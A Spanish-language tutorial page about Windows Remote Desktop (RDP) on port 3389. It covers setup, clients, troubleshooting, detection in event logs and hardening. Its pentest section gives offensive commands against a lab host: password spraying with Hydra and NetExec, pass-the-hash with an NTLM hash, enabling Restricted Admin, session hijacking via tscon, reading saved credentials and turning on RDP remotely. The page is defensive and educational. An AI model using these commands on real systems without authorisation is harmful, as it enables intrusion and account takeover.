---
title: "RDP y puerto 3389: qué es, cómo se usa y cómo se ataca"
description: RDP es el Escritorio remoto de Windows, que usa el puerto 3389. Cómo activarlo, conectarte desde PC, Mac o Linux, probar su seguridad y protegerlo paso a paso.
image: /porta-3389-rdp.webp
draft: false
date: 2027-01-01
categories:
  - networking
subcategories:
  - porte
tags:
  - rdp
  - bluekeep
slug: rdp-puerto-3389
keyword: rdp
ai_label: translated
---
RDP (Remote Desktop Protocol) es el protocolo que te permite usar un ordenador con Windows a distancia, por el puerto 3389. Aquí lo activas, te conectas desde cualquier sistema, ves cómo se ataca en un pentest y cómo cerrarlo bien.

## ¿Qué es RDP y para qué sirve?

RDP son las siglas de **Remote Desktop Protocol**, el protocolo de Microsoft para usar un ordenador a distancia. Ves su pantalla, mueves el ratón y abres programas como si estuvieras sentado delante. En Windows la función se llama **Escritorio remoto**.

Lo usan los técnicos para administrar servidores y quien trabaja desde casa para entrar en el PC de la oficina. Por eso también interesa a quien ataca: con una contraseña válida obtiene un escritorio completo.

![Una conexión RDP pasa por el puerto 3389](data:image/svg+xml;base64,PHN2ZyB2aWV3Qm94PSIwIDAgNTYwIDM5MyIgeG1sbnM9Imh0dHA6Ly93d3cudzMub3JnLzIwMDAvc3ZnIiBmb250LWZhbWlseT0iQXJpYWwsIEhlbHZldGljYSwgc2Fucy1zZXJpZiIgZGF0YS1zcGVjPSJbJnF1b3Q7c2VxdWVuY2UmcXVvdDssIFsmcXVvdDtUdSBQQyB8IFBDIHJlbW90byZxdW90OywgJnF1b3Q7MSAmZ3Q7IDIgfCBQZXRpY2nDs24gcG9yIGVsIHB1ZXJ0byAzMzg5JnF1b3Q7LCAmcXVvdDsyICZndDsgMSB8IFBpZGUgdXN1YXJpbyB5IGNvbnRyYXNlw7FhJnF1b3Q7LCAmcXVvdDsxICZndDsgMiB8IFRlY2xhZG8geSByYXTDs24mcXVvdDssICZxdW90OzIgJmd0OyAxIHwgSW1hZ2VuIGRlIGxhIHBhbnRhbGxhJnF1b3Q7XV0iPgogIDxkZWZzPgogICAgPG1hcmtlciBpZD0iYXJyb3ciIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZmZmZmYiLz4KICAgIDwvbWFya2VyPgogICAgPG1hcmtlciBpZD0iYXJyb3dSZWQiIHZpZXdCb3g9IjAgMCAxMCAxMCIgcmVmWD0iOSIgcmVmWT0iNSIgbWFya2VyV2lkdGg9IjgiIG1hcmtlckhlaWdodD0iOCIgb3JpZW50PSJhdXRvLXN0YXJ0LXJldmVyc2UiPgogICAgICA8cGF0aCBkPSJNMCwwIEwxMCw1IEwwLDEwIHoiIGZpbGw9IiNmZjAxMDMiLz4KICAgIDwvbWFya2VyPgogIDwvZGVmcz4KICA8cmVjdCB3aWR0aD0iNTYwIiBoZWlnaHQ9IjM5MyIgZmlsbD0iIzZiMDAwMSIvPgogIDxsaW5lIHgxPSIxNDYiIHkxPSI3NSIgeDI9IjE0NiIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxsaW5lIHgxPSI0MTQiIHkxPSI3NSIgeDI9IjQxNCIgeTI9IjM4MSIgc3Ryb2tlPSIjZmZmZmZmIiBzdHJva2Utd2lkdGg9IjEiIHN0cm9rZS1kYXNoYXJyYXk9IjYsNCIvPgogIDxyZWN0IHg9IjEzMi4yMTciIHk9Ijg5IiB3aWR0aD0iMjk1LjU2NiIgaGVpZ2h0PSIzNSIgcng9IjYiIGZpbGw9IiMwMDAwMDAiLz4KICA8dGV4dCB4PSIyODAiIHk9IjExMSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIxOCIgZm9udC13ZWlnaHQ9IjYwMCIgZmlsbD0iI2ZmZmZmZiI+MS4gUGV0aWNpw7NuIHBvciBlbCBwdWVydG8gMzM4OTwvdGV4dD4KICA8bGluZSB4MT0iMTQ2IiB5MT0iMTM4IiB4Mj0iNDEwIiB5Mj0iMTM4IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxMzUuNDkxIiB5PSIxNjIiIHdpZHRoPSIyODkuMDE4IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMTg0IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4yLiBQaWRlIHVzdWFyaW8geSBjb250cmFzZcOxYTwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMjExIiB4Mj0iMTUwIiB5Mj0iMjExIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIxODQuNDEyIiB5PSIyMzUiIHdpZHRoPSIxOTEuMTc3IiBoZWlnaHQ9IjM1IiByeD0iNiIgZmlsbD0iIzAwMDAwMCIvPgogIDx0ZXh0IHg9IjI4MCIgeT0iMjU3IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjE4IiBmb250LXdlaWdodD0iNjAwIiBmaWxsPSIjZmZmZmZmIj4zLiBUZWNsYWRvIHkgcmF0w7NuPC90ZXh0PgogIDxsaW5lIHgxPSIxNDYiIHkxPSIyODQiIHgyPSI0MTAiIHkyPSIyODQiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIzIiBtYXJrZXItZW5kPSJ1cmwoI2Fycm93KSIvPgogIDxyZWN0IHg9IjE2MC43MjIiIHk9IjMwOCIgd2lkdGg9IjIzOC41NTYiIGhlaWdodD0iMzUiIHJ4PSI2IiBmaWxsPSIjMDAwMDAwIi8+CiAgPHRleHQgeD0iMjgwIiB5PSIzMzAiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtc2l6ZT0iMTgiIGZvbnQtd2VpZ2h0PSI2MDAiIGZpbGw9IiNmZmZmZmYiPjQuIEltYWdlbiBkZSBsYSBwYW50YWxsYTwvdGV4dD4KICA8bGluZSB4MT0iNDE0IiB5MT0iMzU3IiB4Mj0iMTUwIiB5Mj0iMzU3IiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMyIgbWFya2VyLWVuZD0idXJsKCNhcnJvdykiLz4KICA8cmVjdCB4PSIyMCIgeT0iMjQiIHdpZHRoPSIyNTIiIGhlaWdodD0iNTEiIHJ4PSI4IiBmaWxsPSIjMDAwMDAwIiBzdHJva2U9IiNmZmZmZmYiIHN0cm9rZS13aWR0aD0iMiIvPgogIDx0ZXh0IHg9IjE0NiIgeT0iNTYuNSIgdGV4dC1hbmNob3I9Im1pZGRsZSIgZm9udC1zaXplPSIyMCIgZm9udC13ZWlnaHQ9IjcwMCIgZmlsbD0iI2ZmZmZmZiI+VHUgUEM8L3RleHQ+CiAgPHJlY3QgeD0iMjg4IiB5PSIyNCIgd2lkdGg9IjI1MiIgaGVpZ2h0PSI1MSIgcng9IjgiIGZpbGw9IiMwMDAwMDAiIHN0cm9rZT0iI2ZmZmZmZiIgc3Ryb2tlLXdpZHRoPSIyIi8+CiAgPHRleHQgeD0iNDE0IiB5PSI1Ni41IiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXNpemU9IjIwIiBmb250LXdlaWdodD0iNzAwIiBmaWxsPSIjZmZmZmZmIj5QQyByZW1vdG88L3RleHQ+Cjwvc3ZnPgo=)

## Puerto RDP: 3389 TCP y UDP

El puerto predeterminado es el **3389**. TCP abre la conexión y basta por sí solo. UDP, si está disponible, hace la imagen más fluida.

En Internet muchos lo cambian a otro número, por ejemplo el puerto 33389: reduce el ruido de los bots, pero un escaneo lo encuentra igualmente.

## Cómo activar RDP en Windows 11 y 10

El equipo al que quieres conectarte necesita **Windows Pro** o una edición para empresas. El que usas para conectarte puede tener cualquier edición, incluida Home.

1. Abre **Configuración → Sistema → Escritorio remoto**.
2. Activa la opción y pulsa **Confirmar**.
3. Anota el nombre del PC que aparece en la página.
4. Elige qué usuarios pueden entrar. Los administradores ya pueden hacerlo.

> No abras el puerto 3389 en el router de casa para llegar al PC desde fuera. Primero usa una VPN y luego Escritorio remoto.

### RDP Wrapper en Windows Home: ¿conviene?

**RDP Wrapper** es un programa no oficial que intenta activar Escritorio remoto en las ediciones Home. No te lo recomiendo: la última versión publicada es de 2017, puede dejar de funcionar tras una actualización de Windows y algunos antivirus lo eliminan. Mejor pasa a Windows Pro o usa otro programa de control remoto.

## ¿Cómo conectarse por RDP desde Windows, Mac y Linux?

Con el cliente de tu sistema: en Windows ya está instalado, y la tabla muestra el de cada uno.

| Desde dónde te conectas | Qué usar |
| --- | --- |
| Windows | **Conexión a Escritorio remoto**, ya instalada: búscala escribiendo `mstsc` |
| Mac, iPhone y iPad | **Windows App** de Microsoft |
| Android | **Remote Desktop** de Microsoft |
| Linux | FreeRDP o Remmina |

En Windows también puedes abrirlo desde la terminal. Si el puerto es otro, escríbelo tras los dos puntos:

```bash
# Equipo Windows (hace falta Windows Pro)
mstsc /v:192.168.56.20
# Puerto distinto de 3389
mstsc /v:192.168.56.20:3390
```

Y en Linux, con FreeRDP:

```bash
# Kali y Ubuntu
sudo apt install freerdp2-x11
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /cert:tofu
```

`/cert:tofu` acepta el certificado la primera vez y te avisa si después cambia. En las guías aparece a menudo `/cert:ignore`: quita cualquier aviso, así que úsalo solo en laboratorio.

### Programas gratis para RDP

| Programa | Para qué sirve |
| --- | --- |
| **Remote Desktop Connection Manager** | De Microsoft, para Windows: mantiene ordenados muchos servidores |
| **Remmina** | En Linux, abre RDP, VNC y SSH desde una sola ventana |
| **Apache Guacamole** | Abre RDP dentro del navegador, pasando por un servidor tuyo |
| **Chrome Remote Desktop** | Es de Google y **no usa RDP** ni el puerto 3389. Cómodo también desde el móvil y en Windows Home |

**Ctrl+Alt+Supr** actúa sobre tu ordenador, no sobre el remoto. Desde Windows, dentro de la sesión, pulsa **Ctrl+Alt+Fin**.

### RDP en Ubuntu: conectarse a un PC Linux

También ocurre al revés: puedes entrar por RDP en un equipo Linux. Instala el servidor **xrdp** con `sudo apt install xrdp`; hace falta un entorno gráfico ya instalado. Luego te conectas desde Windows como a otro PC.

### Transferir archivos con RDP

La forma más rápida es copiar y pegar. Para archivos grandes, conecta una carpeta de tu PC: en la sesión aparece como un disco.

```bash
# Conecta la carpeta local tools: en la sesión aparece como disco
xfreerdp /v:192.168.56.20 /u:alice /p:'Spring2027!' /drive:tools,/home/kali/tools +clipboard
```

En Windows lo encuentras en **Mostrar opciones → Recursos locales → Más → Unidades**. Hazlo solo con equipos de confianza: quien controla el equipo remoto puede leer la carpeta que has conectado.

## Cambiar el puerto RDP

Primero mira el número en uso, desde PowerShell como administrador:

```bash
Get-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber'
```

Después elige uno nuevo y ábrelo en el firewall:

```bash
$port = 3390
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' -Name 'PortNumber' -Value $port
New-NetFirewallRule -DisplayName 'RDP TCP 3390' -Direction Inbound -Protocol TCP -LocalPort $port -Action Allow
New-NetFirewallRule -DisplayName 'RDP UDP 3390' -Direction Inbound -Protocol UDP -LocalPort $port -Action Allow
```

Reinicia el PC y conéctate añadiendo el puerto. Cambiar el número **no es una defensa**: solo sirve para recibir menos intentos automáticos.

## Archivos RDP: qué son y cuándo son peligrosos

Un archivo `.rdp` contiene los ajustes de una conexión: dirección, usuario, pantalla, discos que compartir. Con doble clic te conectas.

Es también un truco del phishing. Te llega un archivo `.rdp` por correo, lo abres y tu PC se conecta al servidor de quien ataca, **compartiendo discos y el portapapeles**. Desde abril de 2026 Windows muestra una ventana de aviso y deja desactivadas las redirecciones: activa solo las que necesitas.

Si distribuyes tú los archivos, fírmalos. El primer comando prueba a firmar sin modificar el archivo, el segundo la escribe en el archivo:

```bash
rdpsign /sha256 CERTIFICATE_THUMBPRINT /l office.rdp
rdpsign /sha256 CERTIFICATE_THUMBPRINT office.rdp
```

La firma indica quién creó el archivo. No dice que el servidor sea seguro.

## ¿Qué es mejor, VNC o RDP?

Depende de lo que busques: RDP sirve para trabajar en un PC con Windows; VNC, para mostrar la pantalla de casi cualquier sistema.

| Nombre | Qué es | Cuándo sirve |
| --- | --- | --- |
| **RDP** | El protocolo de Microsoft para usar un PC a distancia | Trabajar en Windows |
| **RDS** | Las funciones de Windows Server que dan escritorio y programas a muchas personas. Usa RDP | Empresas con muchos usuarios |
| VNC | Muestra la pantalla de casi cualquier sistema | Asistencia a quien está frente al PC |
| **VPN** | Conecta tu PC a una red, no a una pantalla | Llegar a la oficina antes de usar RDP |

## RDP no funciona: qué revisar

En el equipo remoto, desde un símbolo del sistema como administrador:

```bash
# 0 = Escritorio remoto activado, 1 = desactivado
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
# La línea rdp-tcp debe estar escuchando
qwinsta
# Qué proceso usa el puerto
netstat -ano | findstr ":3389"
```

| Problema | Causa probable | Qué hacer |
| --- | --- | --- |
| La conexión expira | Firewall, PC apagado o dirección equivocada | Comprueba que el puerto responde desde la misma red |
| Error `0x204` desde Mac o móvil | El PC remoto no responde | Comprueba que Escritorio remoto esté activo y que el firewall lo deje pasar |
| `fDenyTSConnections` vuelve a 1 | Una directiva de grupo lo reescribe | Cambia la directiva, no el registro |
| `rdp-tcp` no está escuchando | El servicio TermService está parado | Reinícialo |
| Contraseña rechazada | Usuario no autorizado o contraseña vacía | Añádelo a los usuarios de Escritorio remoto |

## RDP en un pentest: el puerto 3389

El primer paso es entender qué hay detrás del puerto y qué métodos de acceso acepta:

```bash
nmap -Pn -sV -p 3389 --script rdp-enum-encryption,rdp-ntlm-info 192.168.56.20
```

```text
PORT     STATE SERVICE       VERSION
3389/tcp open  ms-wbt-server xrdp
| rdp-enum-encryption: 
|   Security layer
|     CredSSP (NLA): SUCCESS
|     CredSSP with Early User Auth: SUCCESS
|     Native RDP: SUCCESS
|     RDSTLS: SUCCESS
|     SSL: SUCCESS
|   RDP Encryption level: High
|     128-bit RC4: SUCCESS
|_  RDP Protocol Version:  RDP 5.x, 6.x, 7.x, or 8.x server
```

Es el resultado de un servidor Linux de prueba nuestro. **NLA** (autenticación antes del escritorio) está, pero también está **Native RDP**, el método antiguo: este servidor acepta ambos. Si solo ves CredSSP, NLA es obligatorio. En Windows, el script `rdp-ntlm-info` puede añadir nombre del equipo, dominio y versión, sin contraseña.

### Probar contraseñas sin dejarse engañar

En el laboratorio le dimos a Hydra tres contraseñas para el usuario `prova`. Solo la tercera era la correcta.

```bash
hydra -t 1 -l prova -P passwords.txt rdp://192.168.56.20
```

```text
[WARNING] the rdp module is experimental. Please test, report - and if possible, fix.
[3389][rdp] host: 127.0.0.1   login: prova   password: sbagliata1
1 of 1 target successfully completed, 1 valid password found
```

Hydra marcó como válida `sbagliata1`, que era **incorrecta**. Su módulo RDP es experimental y con este servidor se confunde. Regla sencilla: un resultado vale solo tras un acceso real.

En un dominio de Windows conviene probar **una contraseña con muchos usuarios**, así no bloqueas cuentas:

```bash
# Una sola contraseña para muchos usuarios
nxc rdp 192.168.56.0/24 -u users.txt -p 'Spring2027!' --continue-on-success
# Pares ya conocidos: primera línea con primera línea
nxc rdp 192.168.56.0/24 -u users.txt -p passwords.txt --no-bruteforce
```

Antes, pregunta cuál es la política de bloqueo de cuentas: tras cuántos errores salta y durante cuánto tiempo. Cuando encuentres credenciales válidas, NetExec puede guardar una captura de la pantalla como prueba:

```bash
# Pantalla tras el inicio de sesión
nxc rdp 192.168.56.20 -u alice -p 'Spring2027!' --screenshot --screentime 5
```

### Entrar con el hash: Restricted Admin

Normalmente RDP pide la contraseña real. Si en el equipo está activo el modo **Restricted Admin**, basta el hash NTLM de un administrador. Es un pass the hash con escritorio:

```bash
xfreerdp /v:192.168.56.20 /u:administrator /pth:8846f7eaee8fb117ad06bdd830b7586c
```

Si está desactivado y ya tienes otro acceso de administrador, el valor que hay que cambiar es este. Anótalo en el informe y devuélvelo a su estado al final:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /d 0 /t REG_DWORD
```

### RDP hijacking: tomar la sesión de otro

Quien cierra la ventana sin cerrar sesión deja la sesión abierta. Con permisos de **SYSTEM** puedes retomarla **sin su contraseña**:

```bash
# Quién está conectado y con qué ID
query session
# Desde SYSTEM: trae la sesión 2 a la tuya
tscon 2 /dest:rdp-tcp#5
```

Si en esa lista hay un administrador de dominio, tienes un camino hacia toda la red. Sus credenciales pueden seguir en memoria, donde las lee Mimikatz.

### Credenciales guardadas y archivos olvidados

Tras un acceso, mira qué ha guardado el usuario:

```bash
# Credenciales guardadas por el usuario
cmdkey /list
# Archivos de conexión en las carpetas de los usuarios
dir C:\Users\*.rdp /s /b
```

`cmdkey` muestra los nombres de servidores y usuarios, no las contraseñas. Aun así te dice por dónde seguir.

### BlueKeep: comprobar CVE-2019-0708

**BlueKeep** permite ejecutar código sin contraseña. Afecta a Windows XP, Vista, 7, Server 2003, 2008 y 2008 R2 sin actualizar. Windows 8, Server 2012 y las versiones posteriores no lo sufren. Este módulo solo comprueba:

```bash
msfconsole -q
use auxiliary/scanner/rdp/cve_2019_0708_bluekeep
set RHOSTS 192.168.56.20
run
```

Quédate en la comprobación. El exploit puede bloquear el servidor con una pantalla azul: pruébalo solo si el cliente lo ha pedido por escrito.

### Llegar a RDP dentro de una red

A menudo el 3389 está cerrado desde fuera y abierto por dentro. Si tienes acceso [SSH](/es/articulos/ssh/) a una máquina intermedia, crea un túnel:

```bash
ssh -L 13389:10.10.20.5:3389 alice@192.168.56.10
xfreerdp /v:127.0.0.1:13389 /u:bob
```

Desde ahí empieza el movimiento lateral: pasas de un equipo a otro con credenciales válidas. Si tienes una terminal de administrador pero RDP está apagado, estos comandos lo encienden:

```bash
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="@FirewallAPI.dll,-28752" new enable=Yes
```

Es un cambio muy visible. Si te basta una terminal, WinRM hace menos ruido.

### Sticky Keys: la puerta trasera en la pantalla de inicio de sesión

Pulsando Mayús cinco veces, Windows abre `sethc.exe`. Quien ya es administrador puede hacer que en su lugar se lance el símbolo del sistema, con permisos de SYSTEM y antes del inicio de sesión. Es una forma conocida de **volver a entrar más tarde**. Comprueba si alguien lo ha hecho:

```bash
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\sethc.exe"
```

Si aparece un valor `Debugger`, alguien ha desviado ese programa. Comprueba también que `sethc.exe` siga siendo el archivo firmado por Microsoft.

## Reconocer un ataque RDP en los registros

| Evento | Qué significa | Cuándo preocuparse |
| --- | --- | --- |
| **4624** tipo 10 | Inicio de sesión correcto por Escritorio remoto | Hora o dirección inusuales |
| **4625** | Inicio de sesión fallido | Muchos errores en pocos minutos. Con NLA puede aparecer el tipo 3 |
| **4778** | Sesión retomada | Reconexión sin un nuevo inicio de sesión |
| **4779** | Sesión desconectada | Útil para reconstruir los tiempos |

```bash
# Accesos RDP correctos: hora, usuario, dirección de quien entra
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4624} -MaxEvents 2000 |
  Where-Object { $_.Properties[8].Value -eq 10 } |
  Select-Object TimeCreated, @{n='User';e={$_.Properties[5].Value}}, @{n='IP';e={$_.Properties[18].Value}}
# Accesos fallidos contados por dirección
Get-WinEvent -FilterHashtable @{LogName='Security'; Id=4625} -MaxEvents 2000 |
  Group-Object { $_.Properties[19].Value } | Sort-Object Count -Descending
```

La señal más clara es la secuencia: muchos **4625** desde la misma dirección y luego un **4624** correcto. El registro de Terminal Services también guarda conexiones y desconexiones:

```bash
Get-WinEvent -LogName 'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational' -MaxEvents 20 |
  Select-Object TimeCreated, Id, Message
```

## Cómo defenderse: proteger RDP

- **Nunca el 3389 en Internet.** Pasa por una VPN o por una puerta de enlace de Escritorio remoto.
- **Segundo factor** (MFA) para cada acceso desde fuera.
- **NLA obligatorio**, para que el escritorio se abra solo tras iniciar sesión.
- **Pocos usuarios** en el grupo Usuarios de Escritorio remoto. Revísalo cada mes.
- **Bloqueo de cuentas** tras algunos errores, y contraseñas distintas para cada administrador local.
- **Cierre automático de las sesiones desconectadas** al poco tiempo: frena el robo de sesión.
- **Firewall**: el puerto responde solo a las direcciones de quien administra.
- **Actualizaciones** instaladas, y RDP apagado donde no hace falta.

Quien administra servidores debería conectarse con **Remote Credential Guard**: `mstsc /remoteGuard`. Las credenciales se quedan en tu PC, así que un servidor comprometido no puede robarlas. Funciona con Kerberos, es decir, dentro de un dominio.

## Preguntas frecuentes

**¿RDP es seguro?** Sí, dentro de una red protegida y actualizada, con NLA y segundo factor. Expuesto en Internet con una sola contraseña es uno de los objetivos preferidos.

**¿RDP es como una VPN?** No. RDP te permite usar un único equipo; una VPN te conecta a una red. A menudo se usan juntos.

**¿RDP usa TCP o UDP?** Ambos, por el puerto 3389. TCP es imprescindible; UDP mejora la fluidez.

**¿Puede ver lo que hago quien esté delante del PC?** En general no: en Windows para uso personal la pantalla local se bloquea mientras estás conectado.

**¿Existe un RDP gratis?** Escritorio remoto viene incluido en Windows Pro. Desconfía de los sitios que regalan «free RDP»: son servidores de otros, y quien los gestiona puede ver contraseñas y archivos.

## Fuentes

- [Microsoft: usar Escritorio remoto](https://support.microsoft.com/en-us/windows/how-to-use-remote-desktop-5fe128d5-8fb1-7a23-3b8a-41e636865e8c)
- [Microsoft: cambiar el puerto de Escritorio remoto](https://learn.microsoft.com/en-us/windows-server/remote/remote-desktop-services/clients/change-listening-port)
- [Microsoft: solucionar problemas de Escritorio remoto](https://learn.microsoft.com/en-us/troubleshoot/windows-server/remote/rdp-error-general-troubleshooting)
